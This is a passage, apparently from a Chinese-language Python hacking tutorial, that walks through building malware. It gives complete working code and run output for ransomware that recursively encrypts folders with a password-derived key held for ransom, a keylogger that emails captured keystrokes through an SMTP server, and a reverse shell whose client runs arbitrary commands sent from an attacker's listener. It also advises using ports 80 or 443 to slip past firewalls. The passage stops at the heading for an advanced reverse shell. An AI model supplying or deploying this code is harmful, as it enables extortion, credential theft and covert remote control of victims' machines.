例如，我的家用路由器就包含大量可提取的信息：它开放了FTP端口，使用的是vsftpd 2.0.8或更高版本；在1900端口运行着Dropbear sshd 2012.55版本，或UPnP设备的Portable SDK 1.6.19版本；同时还开放了其他多个端口。对于已连接的设备，共检测到3台机器，我们成功获取了其中大部分设备的IP和MAC地址，甚至发现192.168.1.109上有一个PostgreSQL服务器正在监听5432端口。

很好！从这里开始还有很多可以尝试的事情。其中之一就是尝试Nmap端口扫描器的异步版本。我建议你查阅[python-nmap官方文档](https://example.com)获取详细信息。

附加信息：CPE: cpe:/a:postgresql:postgresql

## 第二章：构建恶意软件

恶意软件是设计用于攻击计算机系统的程序。它常被用于窃取用户计算机中的数据或破坏计算机系统。在本章中，我们将学习如何使用Python构建恶意软件。以下是我们将要创建的程序：

- 我们将创建一个能够加密系统中任何文件或文件夹的程序。加密密钥由密码派生；因此，只有在支付赎金后才能提供密码。
- 我们将创建一个能够记录用户所有按键并通过电子邮件发送或保存到文件中以便后续获取的程序。
- 反向Shell：我们将构建一个执行shell命令并将结果发送回远程机器的程序。之后，我们还会为反向shell添加更多功能，例如截屏、录制麦克风、提取硬件和系统信息，以及下载和上传任何文件。

### 制作勒索软件

#### 简介

勒索软件是一种恶意软件，它会加密系统文件，只有在向攻击者支付一定金额后才会解密。加密是将信息编码，使得只有授权方才能访问的过程。加密主要有两种类型：对称加密和非对称加密。在对称加密（我们将使用）中，用于加密数据的密钥同样可用于解密。相反，在非对称加密中，有两个密钥：一个用于加密（公钥），另一个用于解密（私钥）。因此，构建勒索软件的主要过程就是加密。

勒索软件有很多种类型。我们将构建的这种使用相同的密码来加密和解密数据。换句话说，我们使用密钥派生函数从密码中派生密钥。因此，假设受害者支付了赎金，我们只需提供密码即可解密他们的文件。所以，我们不是随机生成密钥，而是使用密码来派生密钥，并且有专门用于此目的的算法。其中一种算法是Scrypt，这是一种基于密码的密钥派生函数，由Colin Percival于2009年创建。

#### 入门

要开始编写勒索软件，我们将使用cryptography库：

```
$ pip install cryptography
```

市面上有很多加密算法。我们将使用的这个库是基于AES算法构建的。打开一个新文件，将其命名为ransomware.py，并导入以下内容：

```python
import pathlib, os, secrets, base64, getpass
import cryptography
from cryptography.fernet import Fernet
from cryptography.hazmat.primitives.kdf.scrypt import Scrypt
```

现在不用担心这些导入的库。我们将在后续过程中逐步解释代码的每个部分。

#### 从密码派生密钥

首先，密钥派生函数需要在密码被哈希之前添加随机比特；这些比特通常被称为盐值，有助于增强安全性并防止字典攻击和暴力破解攻击。让我们使用`secrets`模块创建一个生成盐值的函数：

```python
def generate_salt(size = 16):
    """Generate the salt used for key derivation,
    `size` is the length of the salt to generate"""
    return secrets.token_bytes(size)
```

我们使用`secrets`模块而不是`random`，因为`secrets`用于生成适用于密码生成、安全令牌、盐值等的密码学强随机数。

接下来，让我们创建一个从密码和盐值派生密钥的函数：

```python
def derive_key(salt, password):
    """Derive the key from the `password` using the passed `salt`"""
    kdf = Scrypt(salt=salt, length=32, n=2**14, r=8, p=1)
    return kdf.derive(password.encode())
```

我们通过传递以下参数来初始化Scrypt算法：

- 期望的密钥长度（本例中为32）。
- n：CPU/内存成本参数，必须大于1且是2的幂。
- r：块大小参数。
- p：并行化参数。

如文档所述，n、r和p可以调整Scrypt算法的计算和内存成本。RFC 7914建议r=8，p=1，而原始Scrypt论文建议n的最小值对于交互式登录应为2**14，对于更敏感的文件应为2**20；你可以查阅文档获取更多信息。

接下来，我们创建一个加载先前生成的盐值的函数：

```python
def load_salt():
    # load salt from salt.salt file
    return open("salt.salt", "rb").read()
```

现在我们有了盐值生成和密钥派生函数，让我们创建从密码生成密钥的核心函数：

```python
def generate_key(password, salt_size=16,
                 load_existing_salt=False, save_salt=True):
    """Generates a key from a `password` and the salt.
    If `load_existing_salt` is True, it'll load the salt from a file
    in the current directory called "salt.salt".
    If `save_salt` is True, then it will generate a new salt
    and save it to "salt.salt"."""
    
    if load_existing_salt:
        # load existing salt
        salt = load_salt()
    elif save_salt:
        # generate new salt and save it
        salt = generate_salt(salt_size)
        with open("salt.salt", "wb") as salt_file:
            salt_file.write(salt)
    
    # generate the key from the salt and the password
    derived_key = derive_key(salt, password)
    
    # encode it using Base 64 and return it
    return base64.urlsafe_b64encode(derived_key)
```

上述函数接受以下参数：
- 用于生成密钥的密码字符串。
- 指示要生成的盐值大小的整数。
- 指示是否加载先前生成的盐值的布尔值。
- 指示是否保存生成的盐值的布尔值。

在我们加载或生成新的盐值后，我们使用derive_key()函数从密码派生密钥，并将密钥作为Base64编码的文本返回。

#### 文件加密

现在，我们进入最激动人心的部分——加密和解密函数：

```python
def encrypt(filename, key):
    """Given a filename (str) and key (bytes), it encrypts the file and write it"""
    f = Fernet(key)
    with open(filename, "rb") as file:
        # read all file data
        file_data = file.read()
        # encrypt data
        encrypted_data = f.encrypt(file_data)
    # write the encrypted file
    with open(filename, "wb") as file:
        file.write(encrypted_data)
```

非常直接：在我们使用传递给此函数的密钥创建Fernet对象后，我们读取文件数据并使用Fernet.encrypt()方法进行加密。之后，我们获取加密数据，并通过简单地以相同的原始文件名写入文件来用加密文件覆盖原始文件。

### 文件解密

好的，加密完成了。现在进入解密功能，过程相同，只是我们将在 Fernet 对象上使用 `decrypt()` 函数，而不是 `encrypt()`：

```python
def decrypt(filename, key):
    """Given a filename (str) and key (bytes), it decrypts the file and write it"""
    f = Fernet(key)
    with open(filename, "rb") as file:
        # read the encrypted data
        encrypted_data = file.read()
        # decrypt data
        try:
            decrypted_data = f.decrypt(encrypted_data)
        except cryptography.fernet.InvalidToken:
            print("[!] Invalid token, most likely the password is incorrect")
            return
        # write the original file
        with open(filename, "wb") as file:
            file.write(decrypted_data)
```

我们添加了一个简单的 try-except 块来处理密码错误时的异常。

### 加密和解密文件夹

很棒！在测试我们的函数之前，我们需要记住，勒索软件会加密整个文件夹甚至整个计算机系统，而不仅仅是一个文件。因此，我们需要编写代码来加密文件夹及其子文件夹和文件。让我们从加密文件夹开始：

```python
def encrypt_folder(foldername, key):
    # if it's a folder, encrypt the entire folder (i.e all the containing files)
    for child in pathlib.Path(foldername).glob("*"):
        if child.is_file():
            print(f"[*] Encrypting {child}")
            encrypt(child, key)
        elif child.is_dir():
            encrypt_folder(child, key)
```

不算太复杂；我们使用 `pathlib` 模块的 `Path()` 类中的 `glob()` 方法来获取该文件夹中的所有子文件夹和文件。它与 `os.scandir()` 类似，不同之处在于 `pathlib` 返回的是 `Path` 对象，而不是普通的 Python 字符串。在 `for` 循环内部，我们检查这个子路径对象是文件还是文件夹。如果它是文件，我们使用之前定义的 `encrypt()` 函数。如果是文件夹，我们递归运行 `encrypt_folder()`，但将子路径传入 `foldername` 参数。

解密文件夹是同样的道理：

```python
def decrypt_folder(foldername, key):
    # if it's a folder, decrypt the entire folder
    for child in pathlib.Path(foldername).glob("*"):
        if child.is_file():
            print(f"[*] Decrypting {child}")
            decrypt(child, key)
        elif child.is_dir():
            decrypt_folder(child, key)
```

太好了！现在，我们所要做的就是使用 `argparse` 模块，使我们的脚本尽可能易于从命令行使用：

```python
if __name__ == "__main__":
    import argparse
    parser = argparse.ArgumentParser(description="File Encryptor Script with a Password")
    parser.add_argument("path", help="Path to encrypt/decrypt, can be a file or an entire folder")
    parser.add_argument("-s", "--salt-size", help="If this is set, a new salt with the passed size is generated", type=int)
    parser.add_argument("-e", "--encrypt", action="store_true", help="Whether to encrypt the file/folder, only -e or -d can be specified.")
    parser.add_argument("-d", "--decrypt", action="store_true", help="Whether to decrypt the file/folder, only -e or -d can be specified.")
    args = parser.parse_args()
    if args.encrypt:
        password = getpass.getpass("Enter the password for encryption: ")
    elif args.decrypt:
        password = getpass.getpass("Enter the password you used for encryption: ")
    if args.salt_size:
        key = generate_key(password, salt_size=args.salt_size, save_salt=True)
    else:
        key = generate_key(password, load_existing_salt=True)
    encrypt_ = args.encrypt
    decrypt_ = args.decrypt
    if encrypt_ and decrypt_:
        raise TypeError("Please specify whether you want to encrypt the file or decrypt it.")
    elif encrypt_:
        if os.path.isfile(args.path):
            # if it is a file, encrypt it
            encrypt(args.path, key)
        elif os.path.isdir(args.path):
            encrypt_folder(args.path, key)
    elif decrypt_:
        if os.path.isfile(args.path):
            decrypt(args.path, key)
        elif os.path.isdir(args.path):
            decrypt_folder(args.path, key)
    else:
        raise TypeError("Please specify whether you want to encrypt the file or decrypt it.")
```

好的，我们期望总共四个参数：要加密或解密的文件夹/文件的路径、盐值大小（如果传递了该参数，则生成一个给定大小的新盐值），以及通过 `-e` 或 `-d` 参数分别指定是加密还是解密。

### 运行代码

要测试我们的脚本，你必须想出一些你不需要的文件，或者你的计算机上其他地方有它们的副本。就我的情况而言，我在 `ransomware.py` 所在的同一目录下创建了一个名为 `test-folder` 的文件夹，并放入了一些 PDF 文档、图片、文本文件和其他文件。以下是其内容：

![](img/34289ac1ca48c20ab28889d99565e5a4_77_0.png)

这是 Files 文件夹中的内容：

![](img/34289ac1ca48c20ab28889d99565e5a4_77_1.png)

其中 Archive 和 Programs 包含一些 zip 文件和可执行文件，让我们尝试加密整个 test-folder 文件夹：

```
$ python ransomware.py -e test-folder -s 32
```

我指定了盐值大小为 32，并将 `test-folder` 传递给了脚本。你将被提示输入加密密码；让我们使用 "1234"：

```
Enter the password for encryption:
```

- Encrypting test-folder\Documents\2171614.xlsx
- Encrypting test-folder\Documents\receipt.pdf
- Encrypting test-folder\Files\Archive\12_compressed.zip
- Encrypting test-folder\Files\Archive\81023_Win.zip
- Encrypting test-folder\Files\Programs\Postman-win64-9.15.2-Setup.exe
- Encrypting test-folder\Pictures\crai.png
- Encrypting test-folder\Pictures\photo-22-09.jpg
- Encrypting test-folder\Pictures\photo-22-14.jpg
- Encrypting test-folder\test.txt
- Encrypting test-folder\test2.txt
- Encrypting test-folder\test3.txt

你将被提示输入密码，`get_pass()` 会隐藏你输入的字符，因此更安全。看起来脚本成功地加密了整个文件夹！你可以自己在一个你创建的文件夹上进行测试（我坚持，请不要在你需要且没有副本的文件上使用它）。文件扩展名保持不变，但如果你右键单击，你将无法读取任何内容。你还会注意到在当前工作目录中出现了 `salt.salt` 文件。不要删除它，因为它是解密过程所必需的。

让我们尝试用错误的密码来解密，比如 "1235" 而不是 "1234"：

```
$ python ransomware.py -d test-folder
```

```
Enter the password you used for encryption:
```

```
[*] Decrypting test-folder\Documents\2171614.xlsx
[!] Invalid token, most likely the password is incorrect
[*] Decrypting test-folder\Documents\receipt.pdf
[!] Invalid token, most likely the password is incorrect
[*] Decrypting test-folder\Files\Archive\12_compressed.zip
[!] Invalid token, most likely the password is incorrect
[*] Decrypting test-folder\Files\Archive\81023_Win.zip
[!] Invalid token, most likely the password is incorrect
[*] Decrypting test-folder\Files\Programs\Postman-win64-9.15.2-Setup.exe
[!] Invalid token, most likely the password is incorrect
[*] Decrypting test-folder\Pictures\crai.png
[!] Invalid token, most likely the password is incorrect
[*] Decrypting test-folder\Pictures\photo-22-09.jpg
[!] Invalid token, most likely the password is incorrect
[*] Decrypting test-folder\Pictures\photo-22-14.jpg
[!] Invalid token, most likely the password is incorrect
[*] Decrypting test-folder\test.txt
[!] Invalid token, most likely the password is incorrect
[*] Decrypting test-folder\test2.txt
[!] Invalid token, most likely the password is incorrect
[*] Decrypting test-folder\test3.txt
[!] Invalid token, most likely the password is incorrect
```

在解密过程中，请不要传递 `-s` 参数，因为它会生成一个新的盐值，并覆盖用于加密的先前盐值，因此你将无法恢复你的文件。

可以编辑代码以防止此参数在解密过程中被使用。
文件夹仍然处于加密状态，因为密码错误。让我们使用正确的密码“1234”重新运行：

```
$ python ransomware.py -d test-folder
Enter the password you used for encryption:
[*] Decrypting test-folder\Documents\2171614.xlsx
[*] Decrypting test-folder\Documents\receipt.pdf
[*] Decrypting test-folder\Files\Archive\12_compressed.zip
[*] Decrypting test-folder\Files\Archive\81023_Win.zip
[*] Decrypting test-folder\Files\Programs\Postman-win64-9.15.2-Setup.exe
[*] Decrypting test-folder\Pictures\crai.png
[*] Decrypting test-folder\Pictures\photo-22-09.jpg
[*] Decrypting test-folder\Pictures\photo-22-14.jpg
[*] Decrypting test-folder\test.txt
[*] Decrypting test-folder\test2.txt
[*] Decrypting test-folder\test3.txt
```

整个文件夹已恢复到原始状态；现在，所有文件都可读了！所以它起作用了！

### 制作键盘记录器

#### 简介

键盘记录器是一种监控技术，用于监视和记录在特定计算机键盘上输入的每个按键。它也被认为是恶意软件，因为它可以在后台不可见地运行，用户无法察觉到该程序的存在。使用键盘记录器，你可以轻松地将其用于不道德的目的；你可以记录用户在键盘上输入的所有内容，包括凭证、私人消息等，并将它们发送回给你。

#### 入门

我们将使用 [keyboard 模块](https://pypi.org/project/keyboard/)；让我们安装它：
```
$ pip install keyboard
```
这个模块允许你完全控制你的键盘，钩取全局事件，注册热键，模拟按键等等，而且它是一个很小的模块。

我们将构建的 Python 脚本将执行以下操作：
- 在后台监听按键。
- 每当一个键被按下并释放时，我们将其添加到一个全局字符串变量中。
- 定期将此字符串变量的内容报告到本地文件（用于上传到 FTP 服务器或使用 Google Drive API）或通过电子邮件发送。

让我们从导入必要的模块开始：
```python
import keyboard # 用于键盘记录
import smtplib # 用于使用 SMTP 协议（gmail）发送电子邮件
# Timer 用于使一个方法在 `interval` 时间后运行
from threading import Timer
from datetime import datetime
from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText
```
如果你选择通过电子邮件报告键盘日志，你应该在 Outlook 或任何其他电子邮件提供商（Gmail 除外）上设置一个电子邮件帐户，并确保允许第三方应用通过电子邮件和密码登录。

如果你考虑报告到你的 Gmail 帐户，Google 不再支持使用像我们这样的第三方应用。因此，你应该考虑[使用 Gmail API](https://developers.google.com/gmail/api) 向你的帐户发送电子邮件。

```python
SEND_REPORT_EVERY = 60 # 以秒为单位，60 表示 1 分钟，以此类推
EMAIL_ADDRESS = "email@provider.tld"
EMAIL_PASSWORD = "password_here"
```
显然，如果你想通过电子邮件报告键盘日志，你应该输入正确的电子邮件地址和密码。将 SEND_REPORT_EVERY 设置为 60 意味着我们每 60 秒（即每分钟）报告一次键盘日志。请根据你的需要随意编辑此值。

表示键盘记录器的最佳方式是为其创建一个类，该类中的每个方法执行特定任务：

```python
class Keylogger:
    def __init__(self, interval, report_method="email"):
        # 我们将把 SEND_REPORT_EVERY 传递给 interval
        self.interval = interval
        self.report_method = report_method
        # 这是包含 `self.interval` 内所有按键日志的字符串变量
        self.log = ""
        # 记录开始和结束日期时间
        self.start_dt = datetime.now()
        self.end_dt = datetime.now()
```
我们将 report_method 默认设置为 "email"，这表示我们将把键盘日志发送到我们的电子邮件，稍后你会看到我们如何传递 "file"，它将保存到本地文件。

self.log 将是包含键盘日志的变量。我们还初始化了两个变量来承载报告周期的开始和结束日期时间；如果我们想通过文件报告，它们有助于生成漂亮的文件名。

#### 制作回调函数

现在，我们需要利用键盘的 `on_release()` 函数，该函数接受一个回调，该回调将在每个 `KEY_UP` 事件（每当你释放键盘上的一个键时）被调用；这个回调接受一个参数，即一个具有 `name` 属性的 `KeyboardEvent`，让我们实现它：

```python
def callback(self, event):
    """每当发生键盘事件时（即在此示例中释放键时），就会调用此回调"""
    name = event.name
    if len(name) > 1:
        # 不是字符，是特殊键（例如 ctrl、alt 等）
        # 用大写字母和 [] 表示
        if name == "space":
            # 用 " " 代替 "space"
            name = " "
        elif name == "enter":
            # 每次按下 ENTER 时添加一个新行
            name = "[ENTER]\n"
        elif name == "decimal":
            name = "."
        else:
            # 用下划线替换空格
            name = name.replace(" ", "_")
            name = f"[{name.upper()}]"
    # 最后，将键名添加到我们的全局 `self.log` 变量中
    self.log += name
```
因此，每当释放一个键时，按下的按钮就会被追加到 self.log 字符串变量中。

许多人联系我，要求为 keyboard 库不支持的特定语言制作键盘记录器。我说你总是可以打印 name 变量，看看它在调试时是什么样子，然后你可以创建一个 Python 字典，将你在控制台中看到的内容映射到你想要的输出。

#### 报告到文本文件

如果你选择将键盘日志报告到本地文件，以下方法负责此操作：

```python
def update_filename(self):
    # 构建由开始和结束日期时间标识的文件名
    start_dt_str = str(self.start_dt)[:-7].replace(" ", "-").replace(":", "")
    end_dt_str = str(self.end_dt)[:-7].replace(" ", "-").replace(":", "")
    self.filename = f"keylog-{start_dt_str}_{end_dt_str}"

def report_to_file(self):
    """此方法在当前目录中创建一个日志文件，其中包含
    `self.log` 变量中的当前键盘日志"""
    # 以写模式打开文件（创建它）
    with open(f"{self.filename}.txt", "w") as f:
        # 将键盘日志写入文件
        print(self.log, file=f)
    print(f"[+] 已保存 {self.filename}.txt")
```
update_filename() 方法很简单；我们获取记录的日期时间并将其转换为可读的字符串。之后，我们基于这些日期构建一个文件名，我们将用它来命名我们的日志文件。

report_to_file() 方法创建一个以 self.filename 为名的新文件，并将键盘日志保存在那里。

#### 通过电子邮件报告

对于第二种报告方法（通过电子邮件），我们需要实现一个方法，当给定一条消息（在此例中为键盘日志）时，将其作为电子邮件发送（有关如何执行此操作的更多信息，请访问[此在线教程](https://example.com)）：

```python
def prepare_mail(self, message):
    """从文本构建 MIMEMultipart 的实用函数
    它创建 HTML 版本和文本版本
    作为电子邮件发送"""
    msg = MIMEMultipart("alternative")
    msg["From"] = EMAIL_ADDRESS
    msg["To"] = EMAIL_ADDRESS
    msg["Subject"] = "键盘记录器日志"
    # 简单的段落，随意编辑以添加花哨的 HTML
    html = f"<p>{message}</p>"
    text_part = MIMEText(message, "plain")
    html_part = MIMEText(html, "html")
    msg.attach(text_part)
    msg.attach(html_part)
    # 制作邮件后，转换回字符串消息
    return msg.as_string()

def sendmail(self, email, password, message, verbose=1):
    # 管理与 SMTP 服务器的连接
    # 在我们的例子中，它用于 Microsoft365、Outlook、Hotmail 和 live.com
```

### 通过电子邮件发送报告

```python
server = smtplib.SMTP(host="smtp.office365.com", port=587)
```

```python
# 连接到SMTP服务器以TLS模式（为了安全）
server.starttls()
```

```python
# 登录到电子邮件账户
server.login(email, password)
```

```python
# 准备完成后发送实际消息
server.sendmail(email, email, self.prepare_mail(message))
```

```python
# 终止会话
server.quit()
```

```python
if verbose:
    print(f"{datetime.now()} - Sent an email to {email} \ncontaining: {message}")
```

`prepare_mail()`方法接受消息作为一个普通的Python字符串，并构建一个MIMEMultipart对象，这使我们能够制作邮件的HTML和文本两个版本。然后，我们在`sendmail()`中使用`prepare_mail()`方法来发送电子邮件。注意，我们使用了Office365 SMTP服务器来登录我们的电子邮件账户。如果你使用其他服务商，请使用他们的SMTP服务器。请查阅[这个最常见电子邮件提供商的SMTP服务器列表](https://docs.python.org/3/library/email-examples.html)。

最后，我们终止SMTP连接并打印一条简单消息。

接下来，我们创建一个方法，用于在每个时间段后报告关键日志。换句话说，它每次都会调用`sendmail()`或`report_to_file()`：

```python
def report(self):
    """This function gets called every `self.interval`.
    It basically sends keylogs and resets `self.log` variable."""
    if self.log:
        # 如果日志中有内容，就报告它
        self.end_dt = datetime.now()
        # 更新 `self.filename`
        self.update_filename()
        if self.report_method == "email":
            self.sendmail(EMAIL_ADDRESS, EMAIL_PASSWORD, self.log)
        elif self.report_method == "file":
            self.report_to_file()
        # 如果你不想在控制台打印，请注释掉下面这行
        print(f"[{self.filename}] - {self.log}")
        self.start_dt = datetime.now()
        self.log = ""
    timer = Timer(interval=self.interval, function=self.report)
    # 设置线程为守护线程（当主线程结束时也结束）
    timer.daemon = True
    # 启动计时器
    timer.start()
```

所以，我们正在检查`self.log`变量是否有内容（用户在此期间按下了什么键）。如果是这种情况，就通过保存到本地文件或作为电子邮件发送来报告它。

然后，我们将`self.interval`（我将其设置为1分钟或60秒，你可以根据需要调整）和函数`self.report()`传递给`Timer()`类，然后在将其设置为守护线程后调用`start()`方法。

这样，我们刚刚实现的方法就会在单独的线程中，基于`report_method`将按键发送到电子邮件或保存到本地文件，并每隔`self.interval`秒递归调用自身。

### 完成键盘记录器

让我们定义调用`on_release()`方法的方法：

```python
def start(self):
    # 记录开始日期时间
    self.start_dt = datetime.now()
    # 启动键盘记录器
    keyboard.on_release(callback=self.callback)
    # 开始报告按键日志
    self.report()
    # 打印一条简单消息
    print(f"{datetime.now()} - Started keylogger")
    # 阻塞当前线程，直到按下CTRL+C
    keyboard.wait()
```

这个`start()`方法是我们将在类外部调用的，因为它是核心方法；我们使用`keyboard.on_release()`方法来传递我们之前定义的`callback()`方法。之后，我们调用在独立线程上运行的`self.report()`方法，最后使用键盘模块的`wait()`方法来阻塞当前线程，以便我们可以通过CTRL+C退出程序。

现在我们完成了键盘记录器类。我们需要做的就是实例化它：

```python
if __name__ == "__main__":
    # 如果你想要一个发送到你邮箱的键盘记录器
    # keylogger = Keylogger(interval=SEND_REPORT_EVERY,
    #                       report_method="email")
    # 如果你想要一个将按键日志记录到本地文件的键盘记录器
    # （然后使用你喜欢的方法发送它）
    keylogger = Keylogger(interval=SEND_REPORT_EVERY,
                          report_method="file")
    keylogger.start()
```

如果你想通过电子邮件接收报告，你应该取消注释第一个实例化，其中`report_method="email"`。否则，如果你想通过文件将按键日志报告到当前目录，那么你应该使用第二个，`report_method`设置为`"file"`。当你使用电子邮件报告执行脚本时，它会记录你的按键。每分钟后，它会将所有日志发送到电子邮件；试试看！

### 运行代码

我将`report_method`设置为`"file"`来运行：

```
$ python keylogger.py
```

60秒后，当前目录中出现了一个新的文本文件，显示了该时间段内按下的键：

![](img/34289ac1ca48c20ab28889d99565e5a4_100_0.png)

### 让我们打开它：

```
keylog-2022-07-12-104241_2022-07-12-104341 - Notepad

File Edit Format View Help
[ENTER]
[RIGHT_SHIFT]I'm runnign thi swith the report_method set to "file"[RIGHT_SHIFT];[BACKSPACE]:[ENTER]
[ENTER]
$ python keyloggerR[RIGHT_SHIFT];py[ENTER]
[ENTER]
I[RIGHT_SHIFT] [BACKSPACE][BACKSPACE][RIGHT_SHIFT]this will be reported inside the file, we wll see![BACKSPACE][BACKSPACE][BAS][BAS][BAS][BAS
```

这太棒了！注意，电子邮件报告方法也有效！只需确保你有正确的电子邮件凭证。

### 制作反向Shell

#### 介绍

获得对被入侵系统的控制权有多种方法。一个常见的做法是获取交互式shell访问权限，这使您能够尝试完全控制操作系统。但是，大多数基础防火墙会阻止直接远程连接。绕过此限制的方法之一是使用反向shell。

反向shell是一个执行本地`cmd.exe`（对于Windows）或`bash`/`zsh`（对于类Unix系统）命令并将输出发送到远程机器的程序。使用反向shell，目标机器会主动连接到攻击者的机器，而攻击者的机器在指定端口上监听传入连接，从而绕过防火墙。

我们将实现的代码的基本思想是，攻击者的机器将持续监听连接。一旦客户端（或目标机器）连接，服务器将向目标机器发送shell命令并期望输出结果。

我们不需要安装任何东西，因为主要操作将使用内置的[socket模块](socket module)。

#### 服务器代码

让我们从服务器代码开始：

```python
import socket
SERVER_HOST = "0.0.0.0"
SERVER_PORT = 5003
BUFFER_SIZE = 1024 * 128  # 消息最大大小128KB，可随意增大
# 用于一次发送两条消息的分隔符字符串
SEPARATOR = ""
# 创建一个socket对象
s = socket.socket()
```

注意我使用了`0.0.0.0`作为服务器IP地址；这意味着本机上的所有IPv4地址。你可能会问为什么我们不直接使用我们的本地IP地址、localhost或`127.0.0.1`？嗯，如果服务器有两个IP地址，一个网络上是`192.168.1.101`，另一个网络上是`10.0.1.1`，而服务器在`0.0.0.0`上监听，那么它将可以通过两个IP访问。另外，如果你希望服务器可以在你的私有网络之外访问，你必须将`SERVER_HOST`设置为`0.0.0.0`，特别是如果你在云虚拟机上。

然后我们指定了一些变量并初始化了TCP套接字。注意我使用了`5003`作为TCP端口。请随意选择`1024`以上的任何端口；确保它未被使用。你还需要在两端（即服务器和客户端）使用相同的端口。

然而，恶意的反向shell通常使用流行端口`80`（即HTTP）或`443`（即HTTPS），这将允许它们绕过目标客户端的防火墙限制；请随意更改并尝试！

现在，让我们将刚刚创建的套接字绑定到我们的IP地址和端口：

```python
# 将套接字绑定到此主机的所有IP地址
s.bind((SERVER_HOST, SERVER_PORT))
```

监听连接：

```python
# 使端口可复用
# 当你在Linux上多次运行服务器时，会引发“地址已使用”错误
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.listen(5)
print(f"Listening as {SERVER_HOST}:{SERVER_PORT} ...")
```

`setsockopt()`函数设置套接字选项。在我们的例子中，我们试图使端口可复用。换句话说，当重新运行相同的脚本时，会引发一个错误，指出地址已被使用。我们使用这一行来防止它，并在新运行中绑定端口。

现在，如果任何客户端尝试连接到服务器，我们需要接受该连接：

```python
# 接受任何尝试的连接
client_socket, client_address = s.accept()
print(f"{client_address[0]}:{client_address[1]}")
```已连接!") `accept()` 函数等待传入连接，并返回一个表示该连接的新套接字（`client_socket`）以及客户端的地址（IP 和端口）。

剩余的服务器代码只有在用户连接到服务器并监听命令时才会执行。让我们从接收客户端发来的包含其当前工作目录的消息开始：

```
# receiving the current working directory of the client
cwd = client_socket.recv(BUFFER_SIZE).decode()
print("[+] Current working directory:", cwd)
```

注意，我们需要在发送前将消息编码为字节。必须使用 `client_socket`（而非服务器套接字）来发送消息。让我们开始主循环，该循环负责发送 Shell 命令、检索结果并将其打印出来：

```
while True:
    # get the command from prompt
    command = input(f"{cwd} $> ")
    if not command.strip():
        # empty command
        continue
    # send the command to the client
    client_socket.send(command.encode())
    if command.lower() == "exit":
        # if the command is exit, just break out of the loop
        break
    # retrieve command results
    output = client_socket.recv(BUFFER_SIZE).decode()
    # split command output and current directory
    results, cwd = output.split(SEPARATOR)
    # print output
    print(results)

# close connection to the client & server connection
client_socket.close()
s.close()
```

在上面的代码中，我们提示服务器用户（即攻击者）输入他们想在客户端执行的命令；我们将该命令发送给客户端，并期望将命令的输出打印到控制台。
注意，我们将输出分成了命令结果和当前工作目录。这是因为客户端会在单次发送操作中发送这两条消息。
如果命令是 `exit`，我们就跳出循环并关闭连接。

#### 客户端代码

现在让我们看看客户端的代码，打开一个新的 `client.py` Python 文件并编写以下内容：

```
import socket, os, subprocess, sys

SERVER_HOST = sys.argv[1]
SERVER_PORT = 5003
BUFFER_SIZE = 1024 * 128  # 128KB max size of messages, feel free to increase
# separator string for sending 2 messages in one go
SEPARATOR = ""
```

上面，我们将 `SERVER_HOST` 设置为从命令行参数传递的值，即服务器机器的 IP 或主机名。如果你在本地网络中，应该通过 Windows 上的 `ipconfig` 或 Linux 上的 `ifconfig` 命令知道服务器的私有 IP。
注意，如果你在同一台机器上测试这两个代码，可以将 `SERVER_HOST` 设置为 `127.0.0.1`，这会正常工作。

让我们创建套接字并连接到服务器：

```
# create the socket object
s = socket.socket()
# connect to the server
s.connect((SERVER_HOST, SERVER_PORT))
```

记住，服务器期望在连接建立后立即收到客户端的当前工作目录。那么让我们发送它：

```
# get the current directory and send it
cwd = os.getcwd()
s.send(cwd.encode())
```

我们使用了 `os` 模块中的 `getcwd()` 函数，它返回当前工作目录。例如，如果你在桌面上执行此代码，它将返回桌面的绝对路径。

进入主循环，我们首先从服务器接收命令，执行它，然后将结果发送回去。以下是相关代码：

```
while True:
    # receive the command from the server
    command = s.recv(BUFFER_SIZE).decode()
    splited_command = command.split()
    if command.lower() == "exit":
        # if the command is exit, just break out of the loop
        break
```

```
    if splited_command[0].lower() == "cd":
        # cd command, change directory
        try:
            os.chdir(''.join(splited_command[1:]))
        except FileNotFoundError as e:
            # if there is an error, set as the output
            output = str(e)
        else:
            # if operation is successful, empty message
            output = ""
    else:
        # execute the command and retrieve the results
```

```
        output = subprocess.getoutput(command)
    # get the current working directory as output
    cwd = os.getcwd()
    # send the results back to the server
    message = f"{output}{SEPARATOR}{cwd}"
    s.send(message.encode())
# close client connection
s.close()
```

首先，我们使用套接字对象的 `recv()` 方法从服务器接收命令；然后检查它是否是 `cd` 命令。如果是，我们使用 `os.chdir()` 函数来更改目录。这样做的原因是 `subprocess.getoutput()` 会生成自己的进程，而不会更改当前 Python 进程的目录。
之后，如果不是 `cd` 命令，那么我们使用 `subprocess.getoutput()` 函数来获取执行命令的输出。
最后，我们准备包含命令输出和工作目录的消息，然后将其发送出去。

### 运行代码

好了，我们已经完成了双方的代码编写。让我们运行它们。首先，你需要运行服务器来监听该端口：

```
$ python server.py
```

然后，你在同一台机器上运行客户端代码用于测试，或者在同一网络或互联网上的另一台机器上运行：

```
$ python client.py 127.0.0.1
```

我在同一台机器上运行客户端。因此，我传递 `127.0.0.1` 作为服务器 IP 地址。如果你在另一台机器上运行客户端，请确保使用服务器的私有 IP 地址。

如果服务器是远程的，并且不在同一个私有网络中，那么你必须确认该端口（在我们的例子中是 5003）是允许的，并且防火墙没有阻止它。

下面是我启动服务器、建立新的客户端连接，然后运行一个演示 `dir` 命令的截图：

```
E:\reverse_shell>python server.py
Listening as 0.0.0.0:5003 ...
127.0.0.1:57652 Connected!
[+] Current working directory: E:\reverse_shell
E:\reverse_shell $> dir
 Volume in drive E is DATA
 Volume Serial Number is 644B-A12C

 Directory of E:\reverse_shell

04/27/2021  11:30 PM    <DIR>          .
04/27/2021  11:30 PM    <DIR>          ..
04/27/2021  11:40 PM             1,460 client.py
09/24/2019  01:47 PM             1,070 README.md
04/27/2021  11:40 PM             1,548 server.py
               3 File(s)          4,078 bytes
               2 Dir(s)  87,579,619,328 bytes free
E:\reverse_shell $> |
```

这是我在客户端运行的情况：

```
E:\reverse_shell>python client.py 127.0.0.1
|
```

不可思议，对吧？你可以执行该操作系统中任何可用的 Shell 命令。在我的例子中，这是一台 Windows 10 机器。因此，我可以运行 `netstat` 命令来查看该机器上的网络连接，或者运行 `ipconfig` 来查看各种网络详细信息。
在接下来的部分中，我们将构建一个更高级版本的反向 Shell，具有以下新增功能：
服务器可以同时接受多个客户端。
添加自定义命令，例如检索系统和硬件信息、截取屏幕截图、在客户端默认麦克风上录制音频，以及下载和上传文件。

### 制作高级反向 Shell

